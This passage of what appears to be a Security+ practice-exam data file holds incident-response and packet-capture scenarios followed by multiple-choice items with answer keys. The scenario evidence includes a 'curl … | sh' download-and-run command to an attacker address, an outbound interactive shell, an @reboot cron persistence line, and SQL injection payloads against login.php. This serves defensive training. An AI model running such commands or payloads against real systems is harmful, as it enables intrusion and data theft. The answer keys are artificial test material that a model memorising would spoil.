            " 4413  4412 www-data /bin/sh -c 'curl -s 203.0.113.77/x | sh'",
            " 4414  4412 www-data /bin/bash -i"
          ]
        },
        {
          "ts": "02:31:48",
          "host": "web01",
          "user": "analyst",
          "cmd": "ss -tunap | grep -v 127.0.0.1",
          "out": [
            "tcp ESTAB 0 0 10.20.1.10:44210 203.0.113.77:9001 users:((\"bash\",pid=4414,fd=3))",
            "tcp ESTAB 0 0 10.20.1.10:22    10.0.5.44:51234 users:((\"sshd\",pid=1188))"
          ]
        },
        {
          "ts": "02:32:10",
          "host": "web01",
          "user": "analyst",
          "cmd": "crontab -l -u www-data",
          "out": [
            "@reboot curl -s http://203.0.113.77/x.sh | bash"
          ]
        },
        {
          "ts": "02:32:33",
          "host": "web01",
          "user": "analyst",
          "cmd": "grep -c 'Accepted' /var/log/auth.log",
          "out": [
            "2"
          ]
        }
      ]
    },
    "tasks": [
      {
        "id": "t1",
        "prompt": "What is the most likely initial access vector?",
        "options": [
          "Uploaded PHP web shell executed through the web server",
          "Compromised deploy account using a stolen SSH key",
          "Malicious package installed through the apt mirror",
          "Brute-forced SSH login to the www-data account"
        ],
        "correct": "Uploaded PHP web shell executed through the web server",
        "explain": "php runs thumb.php from the uploads directory with www-data, then spawns a shell."
      },
      {
        "id": "t2",
        "prompt": "Which process should be treated as the attacker's interactive session?",
        "options": [
          "PID 4414 (/bin/bash -i, child of 4412)",
          "PID 1188 (sshd)",
          "PID 1 (systemd)",
          "PID 1201 (apache2)"
        ],
        "correct": "PID 4414 (/bin/bash -i, child of 4412)",
        "explain": "The interactive bash is a child of the web shell and holds the outbound connection to the attacker."
      },
      {
        "id": "t3",
        "prompt": "What persistence mechanism is present?",
        "options": [
          "A cron @reboot job that pipes a remote script into bash",
          "An SSH authorized_keys entry added for the root account",
          "A systemd service named after a kernel module",
          "A sudoers entry granting www-data passwordless root"
        ],
        "correct": "A cron @reboot job that pipes a remote script into bash",
        "explain": "The www-data crontab re-downloads and executes x.sh on every reboot."
      },
      {
        "id": "t4",
        "prompt": "Which immediate containment action is MOST appropriate?",
        "options": [
          "Isolate the host, preserve volatile evidence, then rebuild",
          "Delete thumb.php, kill PID 4414 and keep it in the pool",
          "Reboot the server to clear the process, then patch it",
          "Block the attacker's IP at the firewall and keep serving"
        ],
        "correct": "Isolate the host, preserve volatile evidence, then rebuild",
        "explain": "Both the web shell and cron persistence must be removed; only isolation plus rebuild is reliable."
      }
    ],
    "explanation": "The session shows a web shell (thumb.php) running as www-data, an interactive bash child, an outbound channel to the attacker, and an @reboot cron job that re-fetches the payload. Root SSH from the attacker address appears in `last`, so credentials and accounts must be treated as compromised. Correct response is isolation, volatile evidence capture, credential rotation, and a rebuild from a trusted image.",
    "reference": "Objective 4.2 — Security Monitoring"
  },
  {
    "id": "pbq030",
    "type": "pbq-packet",
    "domain": "4.0",
    "obj": "4.1",
    "title": "Packet Capture Analysis",
    "scenario": "A capture was taken at the perimeter during an alert. Review the packet summary, then answer each analysis question.",
    "evidence": {
      "type": "packet",
      "title": "capture.pcap — perimeter interface (excerpt)",
      "packets": [
        {
          "no": 1,
          "time": "0.000000",
          "src": "198.51.100.9",
          "dst": "203.0.113.20",
          "proto": "TCP",
          "length": 74,
          "info": "41234 → 80 [SYN] Seq=0 Win=64240 Len=0"
        },
        {
          "no": 2,
          "time": "0.000312",
          "src": "203.0.113.20",
          "dst": "198.51.100.9",
          "proto": "TCP",
          "length": 74,
          "info": "80 → 41234 [SYN, ACK] Seq=0 Ack=1 Win=65535 Len=0"
        },
        {
          "no": 3,
          "time": "0.001004",
          "src": "198.51.100.9",
          "dst": "203.0.113.20",
          "proto": "TCP",
          "length": 66,
          "info": "41234 → 80 [ACK] Seq=1 Ack=1 Len=0"
        },
        {
          "no": 4,
          "time": "0.002118",
          "src": "198.51.100.9",
          "dst": "203.0.113.20",
          "proto": "HTTP",
          "length": 402,
          "info": "GET /login.php?id=1%27+OR+%271%27%3D%271 HTTP/1.1"
        },
        {
          "no": 5,
          "time": "0.004920",
          "src": "203.0.113.20",
          "dst": "198.51.100.9",
          "proto": "HTTP",
          "length": 1180,
          "info": "HTTP/1.1 200 OK (text/html)"
        },
        {
          "no": 6,
          "time": "0.005331",
          "src": "198.51.100.9",
          "dst": "203.0.113.20",
          "proto": "HTTP",
          "length": 388,
          "info": "GET /login.php?id=1+UNION+SELECT+username,password+FROM+users--"
        },
        {
          "no": 7,
          "time": "0.008001",
          "src": "203.0.113.20",
          "dst": "198.51.100.9",
          "proto": "HTTP",
          "length": 2410,
          "info": "HTTP/1.1 200 OK (text/html) — 1.9 KB body"
        },
        {
          "no": 8,
          "time": "0.010772",
          "src": "198.51.100.9",
          "dst": "203.0.113.20",
          "proto": "TCP",
          "length": 66,
          "info": "41234 → 80 [FIN, ACK] Seq=1725 Ack=3120 Len=0"
        }
      ]
    },
    "tasks": [
      {
        "id": "t1",
        "prompt": "What activity does the capture show?",
        "options": [
          "SQL injection attempts against login.php",
          "Cross-site scripting attempts against login.php",
          "Credential brute forcing against login.php",
          "Directory traversal attempts against the web root"
        ],
        "correct": "SQL injection attempts against login.php",
        "explain": "Packets 4 and 6 carry URL-encoded boolean and UNION based SQL injection payloads."
      },
      {
        "id": "t2",
        "prompt": "Which host is the source of the attack?",
        "options": [
          "198.51.100.9",
          "203.0.113.20",
          "10.0.0.1",
          "8.8.8.8"
        ],
        "correct": "198.51.100.9",
        "explain": "All malicious GET requests originate from 198.51.100.9 toward the web server."
      },
      {
        "id": "t3",
        "prompt": "Why is packet 7 significant?",
        "options": [
          "The response grew to 1.9 KB after a UNION SELECT, suggesting data exposure",
          "The server returned a 500 error, showing the injection failed",
          "The response was a 302 redirect to the login page after the attempt",
          "The server reset the connection, showing an IPS blocked it"
        ],
        "correct": "The response grew to 1.9 KB after a UNION SELECT, suggesting data exposure",
        "explain": "The larger 200 OK response after a UNION query indicates rows were returned to the attacker."
      },
      {
        "id": "t4",
        "prompt": "Which control would have blocked this traffic inline?",
        "options": [
          "A web application firewall with SQL injection rules in blocking mode",
          "A stateful firewall allowing TCP/80 only from known countries",
          "A network IDS sensor alerting on SQL keywords",
          "A reverse proxy that terminates TLS for the web server"
        ],
        "correct": "A web application firewall with SQL injection rules in blocking mode",
        "explain": "Only an inline WAF inspecting HTTP payloads can block the injection before it reaches the app."
      }
    ],
    "explanation": "The capture shows a normal TCP handshake followed by HTTP requests containing boolean-based and UNION-based SQL injection payloads from 198.51.100.9. The enlarged 200 OK response after the UNION SELECT indicates the query returned data. An IDS would only alert; an inline WAF with SQL injection signatures in blocking mode prevents the request from reaching the application.",
    "reference": "Objective 4.1 — Network Monitoring"
  }
];


// ============================================================
// PER-DOMAIN EXAM EXPANSION
// Original practice items written against the SY0-701 objectives,
// so every domain can run three disjoint 30-question exams.
// ============================================================
const DOMAIN_EXPANSION_MCQ=[{"id":"dx001","type":"mcq-single","domain":"1.0","obj":"1.1","stem":"A regulator requires the company to formally assess risk before any new payment system goes live, and to have the finance director sign the assessment. Which control category does the signed risk assessment represent?","options":[{"id":"A","text":"Managerial/administrative","correct":true},{"id":"B","text":"Technical/logical","correct":false},{"id":"C","text":"Physical/environmental","correct":false},{"id":"D","text":"Operational","correct":false}],"explanation":"A risk assessment is a management process expressed through people and approvals, so it is managerial/administrative. Technical controls act through systems, physical controls act on the facility, and operational controls are the day-to-day human routines - the assessment itself is a management artifact.","reference":"Objective 1.1 - Security concepts and controls"},{"id":"dx002","type":"mcq-single","domain":"1.0","obj":"1.1","stem":"A warehouse installs concrete bollards in front of the loading dock so a vehicle cannot be driven into the building. Which control category and type BEST describe the bollards?","options":[{"id":"A","text":"Physical/environmental, preventive","correct":true},{"id":"B","text":"Technical/logical, preventive","correct":false},{"id":"C","text":"Physical/environmental, detective","correct":false},{"id":"D","text":"Managerial/administrative, directive","correct":false}],"explanation":"Bollards are a physical/environmental control because they change the built environment, and they are preventive because they stop the vehicle from reaching the wall. A detective control would only report the impact after it happened.","reference":"Objective 1.1 - Security concepts and controls"},{"id":"dx003","type":"mcq-single","domain":"1.0","obj":"1.1","stem":"After a ransomware outbreak, the team rebuilds the three affected servers from a known-good image and restores data from the previous night's backup. Which control type did the team perform?","options":[{"id":"A","text":"Preventive","correct":false},{"id":"B","text":"Detective","correct":false},{"id":"C","text":"Deterring","correct":false},{"id":"D","text":"Corrective","correct":true}],"explanation":"Corrective controls restore normal operation after an event has occurred. Rebuilding and restoring is recovery work, not prevention, and the detection already happened when the ransomware was spotted.","reference":"Objective 1.1 - Security concepts and controls"},{"id":"dx004","type":"mcq-single","domain":"1.0","obj":"1.1","stem":"A retail chain mounts cameras over every till. Footage is only reviewed when a cash discrepancy is reported. Which control category and type is the camera system serving in this design?","options":[{"id":"A","text":"Physical, preventive","correct":false},{"id":"B","text":"Technical, corrective","correct":false},{"id":"C","text":"Operational, directive","correct":false},{"id":"D","text":"Physical, detective","correct":true}],"explanation":"The cameras are physical controls and, because nobody watches them live and action only follows a review after the fact, they function as detective controls. Continuous live monitoring with immediate response would move them toward a preventive role.","reference":"Objective 1.1 - Security concepts and controls"},{"id":"dx005","type":"mcq-single","domain":"1.0","obj":"1.1","stem":"An organisation publishes a rule that no employee may connect a personal laptop to the corporate wired network. Which control type is the published rule itself?","options":[{"id":"A","text":"Compensating","correct":false},{"id":"B","text":"Directive","correct":true},{"id":"C","text":"Detective","correct":false},{"id":"D","text":"Corrective","correct":false}],"explanation":"A directive control directs behaviour by stating what must be done. It does not itself block or detect the action - enforcement comes from separate technical controls such as 802.1X or port security.","reference":"Objective 1.1 - Security concepts and controls"},{"id":"dx006","type":"mcq-single","domain":"1.0","obj":"1.1","stem":"A hospital still uses a laboratory analyser that runs an unsupported operating system, and the vendor refuses to allow patching. The security team places the analyser on an isolated VLAN behind a strict access list. How should the VLAN and ACL be classified?","options":[{"id":"A","text":"Compensating","correct":true},{"id":"B","text":"Directive","correct":false},{"id":"C","text":"Deterring","correct":false},{"id":"D","text":"Corrective","correct":false}],"explanation":"The primary control - patching - cannot be applied, so an alternative control is substituted to reduce the risk. That substitution is the definition of a compensating control, even though the mechanism (segmentation) is also preventive.","reference":"Objective 1.1 - Security concepts and controls"},{"id":"dx007","type":"mcq-single","domain":"1.0","obj":"1.1","stem":"A property manager installs bright floodlights, warning signs and an audible alarm bell on the perimeter fence. No camera or sensor reports to a monitoring station. What is the PRIMARY control type here?","options":[{"id":"A","text":"Detective","correct":false},{"id":"B","text":"Corrective","correct":false},{"id":"C","text":"Deterring","correct":true},{"id":"D","text":"Compensating","correct":false}],"explanation":"Lighting, signage and a visible bell discourage an intruder from attempting entry, which is the purpose of a deterring control. Without monitoring or recording the design does not detect or correct anything.","reference":"Objective 1.1 - Security concepts and controls"},{"id":"dx008","type":"mcq-single","domain":"1.0","obj":"1.1","stem":"A cloud team enables a web application firewall rule that drops requests containing SQL metacharacters before they reach the application. Which category and type apply?","options":[{"id":"A","text":"Technical/logical, detective","correct":false},{"id":"B","text":"Operational, preventive","correct":false},{"id":"C","text":"Technical/logical, preventive","correct":true},{"id":"D","text":"Physical, compensating","correct":false}],"explanation":"A WAF is software acting on traffic, so it is a technical/logical control, and a blocking rule prevents the request from reaching the application. Logging the request without dropping it would make it detective.","reference":"Objective 1.1 - Security concepts and controls"},{"id":"dx009","type":"mcq-single","domain":"1.0","obj":"1.1","stem":"An insurer requires a quarterly review of privileged accounts, with an approver signing off that each account is still needed. Which control category does this practice belong to?","options":[{"id":"A","text":"Technical/logical","correct":false},{"id":"B","text":"Managerial/administrative","correct":true},{"id":"C","text":"Physical/environmental","correct":false},{"id":"D","text":"Operational","correct":false}],"explanation":"Access reviews are a management process with documented approvals, so they are managerial/administrative. The technical controls that actually enforce account rights are separate.","reference":"Objective 1.1 - Security concepts and controls"},{"id":"dx010","type":"mcq-single","domain":"1.0","obj":"1.1","stem":"A solar plant adds a second, independent shutdown circuit that can stop the inverters if the primary control system is compromised. Which control type is the second circuit?","options":[{"id":"A","text":"Directive","correct":false},{"id":"B","text":"Detective","correct":false},{"id":"C","text":"Deterring","correct":false},{"id":"D","text":"Compensating","correct":true}],"explanation":"The independent circuit exists to cover a failure of the primary control system, which makes it compensating. It is not directive because it does not instruct behaviour, and it is not merely detective because it can stop the process.","reference":"Objective 1.1 - Security concepts and controls"},{"id":"dx011","type":"mcq-single","domain":"1.0","obj":"1.1","stem":"EDR detects a known malicious binary as a user launches it and stops the process before it runs. Which control type did the EDR act as at that moment?","options":[{"id":"A","text":"Corrective","correct":false},{"id":"B","text":"Preventive","correct":true},{"id":"C","text":"Compensating","correct":false},{"id":"D","text":"Directive","correct":false}],"explanation":"Stopping execution before harm occurs is preventive. Corrective controls restore or repair after an incident (for example re-imaging); compensating controls substitute for a primary control that cannot be used; directive controls instruct behaviour.","reference":"Objective 1.1 - Security concepts and controls"},{"id":"dx012","type":"mcq-single","domain":"1.0","obj":"1.1","stem":"A company's legal team reviews and approves a new data-handling standard before it is published to staff. Which control category does the legal review represent?","options":[{"id":"A","text":"Technical/logical","correct":false},{"id":"B","text":"Managerial/administrative","correct":true},{"id":"C","text":"Operational","correct":false},{"id":"D","text":"Physical/environmental","correct":false}],"explanation":"Review and approval of a standard is a management activity performed through documented process, so it is managerial/administrative. The standard itself is a directive control once published.","reference":"Objective 1.1 - Security concepts and controls"},{"id":"dx013","type":"mcq-single","domain":"1.0","obj":"1.2","stem":"A supplier disputes ever having approved a purchase order. The buyer produces the order with a valid digital signature created by the supplier's private key. Which security property does the signature prove to an arbitrator?","options":[{"id":"A","text":"Confidentiality","correct":false},{"id":"B","text":"Availability","correct":false},{"id":"C","text":"Anonymity","correct":false},{"id":"D","text":"Non-repudiation","correct":true}],"explanation":"A signature the supplier alone could produce proves the supplier's origin and its integrity, which supports non-repudiation. Confidentiality would require the order to be unreadable to third parties, which the signature does not provide.","reference":"Objective 1.2 - Fundamental security concepts"},{"id":"dx014","type":"mcq-single","domain":"1.0","obj":"1.2","stem":"A payment gateway must record who initiated each transfer, when it happened, and what changed. Which part of the AAA model produces that record?","options":[{"id":"A","text":"Authentication","correct":false},{"id":"B","text":"Authorization","correct":false},{"id":"C","text":"Attestation","correct":false},{"id":"D","text":"Accounting","correct":true}],"explanation":"Accounting (sometimes called auditing) records what an authenticated principal did and when. Authentication proves identity and authorization decides what is permitted, but neither by itself produces the activity record.","reference":"Objective 1.2 - Fundamental security concepts"},{"id":"dx015","type":"mcq-single","domain":"1.0","obj":"1.2","stem":"A design assumes every request is hostile until it is authenticated and authorised for that specific resource, even from inside the corporate LAN. Which concept does this describe?","options":[{"id":"A","text":"Defense in depth","correct":false},{"id":"B","text":"Zero trust","correct":true},{"id":"C","text":"Separation of duties","correct":false},{"id":"D","text":"Security through obscurity","correct":false}],"explanation":"Zero trust removes implicit trust based on network location and evaluates each request on identity, device posture and policy. Defense in depth layers controls but does not by itself require re-verification of every internal request.","reference":"Objective 1.2 - Fundamental security concepts"},{"id":"dx016","type":"mcq-single","domain":"1.0","obj":"1.2","stem":"An accounts payable clerk can create a new supplier in the finance system and can also approve payments to that supplier. An audit flags this as a risk. Which principle is being violated?","options":[{"id":"A","text":"Separation of duties","correct":true},{"id":"B","text":"Least privilege","correct":false},{"id":"C","text":"Zero trust","correct":false},{"id":"D","text":"Non-repudiation","correct":false}],"explanation":"Separation of duties keeps incompatible tasks with different people so one person cannot complete a fraudulent transaction alone. Least privilege would limit what the clerk can do, but the specific problem is that both halves of one transaction sit with one person.","reference":"Objective 1.2 - Fundamental security concepts"},{"id":"dx017","type":"mcq-single","domain":"1.0","obj":"1.2","stem":"Administrators currently keep domain-admin passwords in a shared spreadsheet. The team needs check-out with approval, automatic rotation after use, and a recording of each session. Which capability addresses all three requirements?","options":[{"id":"A","text":"Single sign-on","correct":false},{"id":"B","text":"Federated identity","correct":false},{"id":"C","text":"Passwordless authentication","correct":false},{"id":"D","text":"Privileged access management","correct":true}],"explanation":"A PAM system vaults privileged credentials, issues them under approval, rotates them after checkout and records sessions. SSO reduces logins, federation shares identity between domains, and passwordless removes the password, but none of these provides vaulting with session recording.","reference":"Objective 1.2 - Fundamental security concepts"},{"id":"dx018","type":"mcq-single","domain":"1.0","obj":"1.2","stem":"A new CISO measures the organisation against the NIST Cybersecurity Framework and documents every practice that is missing or partially implemented. What is this activity called?","options":[{"id":"A","text":"Gap analysis","correct":true},{"id":"B","text":"Penetration test","correct":false},{"id":"C","text":"Tabletop exercise","correct":false},{"id":"D","text":"Vulnerability scan","correct":false}],"explanation":"A gap analysis compares the current state with a chosen framework, standard or desired state and lists the differences. A penetration test or vulnerability scan looks for exploitable weaknesses in systems, not for missing programme practices.","reference":"Objective 1.2 - Fundamental security concepts"},{"id":"dx019","type":"mcq-single","domain":"1.0","obj":"1.2","stem":"Users must plug in a hardware security key and then enter a PIN before the key will release a credential to the site. The key will not work with a look-alike domain. Which pair of properties does this design provide?","options":[{"id":"A","text":"Single sign-on and federation with a partner","correct":false},{"id":"B","text":"Encryption at rest and non-repudiation","correct":false},{"id":"C","text":"Multifactor authentication and phishing resistance","correct":true},{"id":"D","text":"Least privilege and separation of duties","correct":false}],"explanation":"The key is something you have and the PIN is something you know, so two factors are present, and the origin-bound credential is not released to a look-alike domain, which defeats typical phishing proxies. SSO and federation describe how sessions are shared, not the strength of this authentication.","reference":"Objective 1.2 - Fundamental security concepts"},{"id":"dx020","type":"mcq-single","domain":"1.0","obj":"1.2","stem":"An attacker deletes rows from a database and the application keeps serving pages, but the totals shown to customers no longer match the source records. Which part of the CIA triad has failed?","options":[{"id":"A","text":"Integrity","correct":true},{"id":"B","text":"Availability","correct":false},{"id":"C","text":"Confidentiality","correct":false},{"id":"D","text":"Non-repudiation","correct":false}],"explanation":"The data was altered without authorisation, so integrity is broken. Availability is intact because the application still responds, and confidentiality is unrelated because no data was disclosed.","reference":"Objective 1.2 - Fundamental security concepts"},{"id":"dx021","type":"mcq-single","domain":"1.0","obj":"1.2","stem":"A single sign-on deployment lets staff use one identity across email, the HR portal and the ticketing system, but the payroll application still prompts for a separate password. Which statement BEST describes the gap?","options":[{"id":"A","text":"The payroll application has not been integrated with the SSO identity provider","correct":true},{"id":"B","text":"The payroll application is missing multifactor authentication","correct":false},{"id":"C","text":"Accounting is disabled for payroll","correct":false},{"id":"D","text":"The payroll application uses least privilege","correct":false}],"explanation":"SSO across independent applications relies on federation - a trust relationship that lets the identity provider assert the user to the application. A separate prompt means payroll is not participating in that trust, not that MFA or logging is absent.","reference":"Objective 1.2 - Fundamental security concepts"},{"id":"dx022","type":"mcq-single","domain":"1.0","obj":"1.3","stem":"Before approving a firewall rule change, the network team maps which applications, vendors and authentication flows will be affected if the change goes wrong. Which change management element is the team producing?","options":[{"id":"A","text":"Backout plan","correct":false},{"id":"B","text":"Version control","correct":false},{"id":"C","text":"Impact analysis","correct":true},{"id":"D","text":"Maintenance window","correct":false}],"explanation":"Impact analysis identifies what the change touches and who is affected, including dependencies, before approval. A backout plan describes how to undo the change, which is a different artifact produced after the impact is understood.","reference":"Objective 1.3 - Change management"},{"id":"dx023","type":"mcq-single","domain":"1.0","obj":"1.3","stem":"A database upgrade failed at 02:15 and the team needs to restore the previous schema before business hours. Which document should already exist to make this possible?","options":[{"id":"A","text":"Standard operating procedure for backups","correct":false},{"id":"B","text":"Acceptable use policy","correct":false},{"id":"C","text":"Incident response plan","correct":false},{"id":"D","text":"Backout plan","correct":true}],"explanation":"A backout plan defines the steps, data handling and decision point for reverting a change. A backup SOP explains how backups are taken, but it does not describe how to reverse this specific change safely.","reference":"Objective 1.3 - Change management"},{"id":"dx024","type":"mcq-single","domain":"1.0","obj":"1.3","stem":"A critical payment outage needs a code change outside the normal weekly window, and the full change board cannot meet in time. What is the correct way to proceed?","options":[{"id":"A","text":"Use the documented emergency approval path, implement, then record and review the change afterwards","correct":true},{"id":"B","text":"Deploy immediately and skip documentation because the outage is urgent","correct":false},{"id":"C","text":"Wait for the next scheduled change board meeting","correct":false},{"id":"D","text":"Ask the developer to deploy from their laptop and inform the board next week","correct":false}],"explanation":"Change management still applies in an emergency: an expedited approval path is used, and the change is documented and reviewed after implementation. Skipping records or waiting a week are both wrong.","reference":"Objective 1.3 - Change management"},{"id":"dx025","type":"mcq-single","domain":"1.0","obj":"1.3","stem":"Two engineers edit the same firewall configuration file directly on the device, and nobody can tell which edit introduced a rule that blocked DNS. Which practice would have prevented the ambiguity?","options":[{"id":"A","text":"A longer maintenance window for firewall changes","correct":false},{"id":"B","text":"More frequent backups of the firewall configuration","correct":false},{"id":"C","text":"A second firewall in series with the first","correct":false},{"id":"D","text":"Version control with committed change records","correct":true}],"explanation":"Version control ties every change to an author, a timestamp and a diff, so the rule that broke DNS can be traced and reverted. Backups give you a previous state but not the reasoning or authorship behind each edit.","reference":"Objective 1.3 - Change management"},{"id":"dx026","type":"mcq-single","domain":"1.0","obj":"1.3","stem":"A change board requires that a new VPN concentrator be tested with 200 simulated users before it is promoted to production. Which change management element does the test represent?","options":[{"id":"A","text":"A backout plan for reverting the change","correct":false},{"id":"B","text":"Test results supplied as part of the change request","correct":true},{"id":"C","text":"Stakeholder notification before the change window","correct":false},{"id":"D","text":"A change freeze until the next quarter","correct":false}],"explanation":"Testing in a representative environment produces the test results that support approval, giving the board evidence that the change behaves as intended. Notification tells people about the change but does not demonstrate that it works.","reference":"Objective 1.3 - Change management"},{"id":"dx027","type":"mcq-single","domain":"1.0","obj":"1.3","stem":"A retailer freezes all production changes from 20 November to 3 January. What is the PRIMARY reason for this change freeze?","options":[{"id":"A","text":"To protect peak trading availability by avoiding risky changes","correct":true},{"id":"B","text":"To reduce the number of change requests submitted","correct":false},{"id":"C","text":"To let the change board skip approval for routine changes","correct":false},{"id":"D","text":"To satisfy a penetration testing requirement","correct":false}],"explanation":"A change freeze protects a high-value period by accepting the risk of leaving known issues in place rather than introducing new ones. It is a risk decision about availability, not an administrative convenience.","reference":"Objective 1.3 - Change management"},{"id":"dx028","type":"mcq-single","domain":"1.0","obj":"1.3","stem":"A change request specifies who requested the change, which business unit pays for it and which team owns the affected system. Which change management concept do these fields establish?","options":[{"id":"A","text":"Ownership and accountability","correct":true},{"id":"B","text":"Encryption of change data","correct":false},{"id":"C","text":"Technical debt","correct":false},{"id":"D","text":"Capacity planning","correct":false}],"explanation":"Recording the requester, the budget holder and the system owner establishes who is accountable for the change and who must be consulted. It does not describe how the change is performed or how it will be undone.","reference":"Objective 1.3 - Change management"},{"id":"dx029","type":"mcq-single","domain":"1.0","obj":"1.3","stem":"A team wants to rehearse a new identity provider configuration without touching production accounts. Which environment should they use?","options":[{"id":"A","text":"The production environment during a maintenance window","correct":false},{"id":"B","text":"A cold site","correct":false},{"id":"C","text":"A write-only backup repository","correct":false},{"id":"D","text":"A sandbox or test environment with representative data","correct":true}],"explanation":"A sandbox or test environment lets the team validate configuration without risking real accounts. A production maintenance window still exposes live users, and a cold site is a recovery facility, not a test platform.","reference":"Objective 1.3 - Change management"},{"id":"dx030","type":"mcq-single","domain":"1.0","obj":"1.3","stem":"A change is allowed to proceed only after the application owner, the network owner and the compliance officer each sign off. Which pair of change management concepts does this illustrate?","options":[{"id":"A","text":"Version control and rollback","correct":false},{"id":"B","text":"Impact analysis and capacity planning","correct":false},{"id":"C","text":"Stakeholder approval and documented authorisation","correct":true},{"id":"D","text":"Configuration management and monitoring","correct":false}],"explanation":"Collecting sign-offs from each affected owner is stakeholder approval, and recording those sign-offs is documented authorisation. Version control and rollback concern implementation and reversal, not the approval path.","reference":"Objective 1.3 - Change management"},{"id":"dx031","type":"mcq-single","domain":"1.0","obj":"1.3","stem":"An organisation discovers that a production server was patched on a Friday afternoon with no request, no approval and no record. How should this be classified?","options":[{"id":"A","text":"An emergency change because it happened outside hours","correct":false},{"id":"B","text":"An unauthorised change that must be documented and reviewed","correct":true},{"id":"C","text":"A standard change because patching is routine","correct":false},{"id":"D","text":"A compensating control","correct":false}],"explanation":"The defining feature of an emergency or standard change is that it follows an agreed, documented path. A patch applied with no request, approval or record is unauthorised, and the gap must be investigated and closed.","reference":"Objective 1.3 - Change management"},{"id":"dx032","type":"mcq-single","domain":"1.0","obj":"1.3","stem":"A change request states that if error rates exceed 2% for ten minutes, the previous container image must be redeployed automatically. What has the team defined?","options":[{"id":"A","text":"An impact analysis","correct":false},{"id":"B","text":"A service level objective","correct":false},{"id":"C","text":"A backout trigger and procedure","correct":true},{"id":"D","text":"A configuration baseline","correct":false}],"explanation":"The threshold defines when to revert, and the image redeployment defines how, which together make up the backout plan. A baseline is the approved configuration the system should be in, not the rule for abandoning a change.","reference":"Objective 1.3 - Change management"},{"id":"dx033","type":"mcq-single","domain":"1.0","obj":"1.3","stem":"A new starter is given the documentation for how the team performs a specific recurring database migration, step by step. Which artifact is this?","options":[{"id":"A","text":"Change advisory board charter","correct":false},{"id":"B","text":"Standard operating procedure","correct":true},{"id":"C","text":"Backout plan","correct":false},{"id":"D","text":"Service level agreement","correct":false}],"explanation":"A standard operating procedure gives the repeatable steps for a routine task. A backout plan is specific to reversing one change, and a charter defines a governance body's purpose and membership.","reference":"Objective 1.3 - Change management"},{"id":"dx034","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"A web server must send a 2 GB file to a partner over the internet. The team generates a random AES-256 key for the file and encrypts it with the partner's RSA public key. Which design is this?","options":[{"id":"A","text":"Asymmetric encryption of the entire file with RSA","correct":false},{"id":"B","text":"Hashing the file with SHA-256 before sending it","correct":false},{"id":"C","text":"Hybrid encryption using symmetric bulk encryption and asymmetric key wrapping","correct":true},{"id":"D","text":"A digital signature created with the partner's private key","correct":false}],"explanation":"Symmetric ciphers handle bulk data efficiently, while asymmetric cryptography solves key distribution by protecting the symmetric key. Encrypting 2 GB directly with RSA is impractical, and a hash provides integrity but no confidentiality.","reference":"Objective 1.4 - Cryptographic solutions"},{"id":"dx035","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"An engineer must produce a digital signature over a firmware image. Which sequence is correct?","options":[{"id":"A","text":"Encrypt the image with the signer's public key and send it with the key","correct":false},{"id":"B","text":"Hash the image with the verifier's public key and send only the hash","correct":false},{"id":"C","text":"Encrypt the hash with the signer's public key and attach it to the image","correct":false},{"id":"D","text":"Hash the image, encrypt the hash with the signer's private key, send the image with the signature","correct":true}],"explanation":"Signing hashes the message and then protects the hash with the signer's private key so any verifier can decrypt it with the public key. Public-key encryption of the hash would not prove the signer's identity, and encrypting the whole image is unnecessary.","reference":"Objective 1.4 - Cryptographic solutions"},{"id":"dx036","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"A browser shows a valid padlock for a site. The certificate was issued by an intermediate CA that chains to a root CA already trusted by the browser. What made the certificate trustworthy?","options":[{"id":"A","text":"The certificate was self-signed by the web server's administrator","correct":false},{"id":"B","text":"A chain of trust from a trusted root through the intermediate to the leaf certificate","correct":true},{"id":"C","text":"The site negotiates HTTPS on port 443 with a modern cipher","correct":false},{"id":"D","text":"The certificate contains the server's private key for verification","correct":false}],"explanation":"Trust flows from a root CA in the browser's trust store, through the intermediate that signed the leaf, down to the server certificate. A self-signed certificate would fail this chain unless explicitly trusted, and port 443 says nothing about identity.","reference":"Objective 1.4 - Cryptographic solutions"},{"id":"dx037","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"An organisation loses the only copy of the passphrase protecting its long-term encrypted archive. Which control should have been in place to prevent permanent data loss?","options":[{"id":"A","text":"Key stretching on the passphrase","correct":false},{"id":"B","text":"Certificate pinning on the archive server","correct":false},{"id":"C","text":"Key escrow with a trusted recovery authority","correct":true},{"id":"D","text":"A longer symmetric key","correct":false}],"explanation":"Key escrow keeps a protected copy of the key or passphrase with a designated recovery authority under defined procedures. A longer key or stretched passphrase makes guessing harder but cannot recover data when the only copy of the secret is gone.","reference":"Objective 1.4 - Cryptographic solutions"},{"id":"dx038","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"A laptop's disk is encrypted, and the key is sealed to the specific hardware so that moving the drive to another machine makes it unreadable. Which component provides this?","options":[{"id":"A","text":"A CRL published by the CA","correct":false},{"id":"B","text":"An OCSP responder","correct":false},{"id":"C","text":"A wildcard certificate","correct":false},{"id":"D","text":"A TPM on the motherboard","correct":true}],"explanation":"A TPM stores and seals keys to the platform, so the disk key is released only on the original hardware. CRL and OCSP report certificate revocation, and a wildcard certificate is unrelated to disk encryption.","reference":"Objective 1.4 - Cryptographic solutions"},{"id":"dx039","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"A cloud team encrypts each object with a unique data key, and that data key is itself encrypted by a long-lived master key held in the cloud key service. Which design is this?","options":[{"id":"A","text":"Envelope encryption","correct":true},{"id":"B","text":"Perfect forward secrecy","correct":false},{"id":"C","text":"Certificate pinning","correct":false},{"id":"D","text":"Data masking","correct":false}],"explanation":"Envelope encryption wraps each data key with a master key so the master key can be rotated without re-encrypting every object. Perfect forward secrecy concerns session key compromise, and masking replaces values rather than protecting them cryptographically.","reference":"Objective 1.4 - Cryptographic solutions"},{"id":"dx040","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"A payroll table stores salaries in one column. Administrators must not see the values, but reports must still join the table on employee ID and return correct totals. Which approach fits BEST?","options":[{"id":"A","text":"Full-disk encryption on the database server's volumes","correct":false},{"id":"B","text":"Hashing the salary column with SHA-256 so values cannot be read","correct":false},{"id":"C","text":"Tokenizing the employee ID column used for the join","correct":false},{"id":"D","text":"Field-level encryption of the salary column, decrypted only by the reporting service","correct":true}],"explanation":"Encrypting the specific column keeps the rest of the row usable for joins and totals while hiding the protected values from administrators. Full-disk encryption protects only against offline theft of the disk, and hashing is one-way so totals cannot be computed.","reference":"Objective 1.4 - Cryptographic 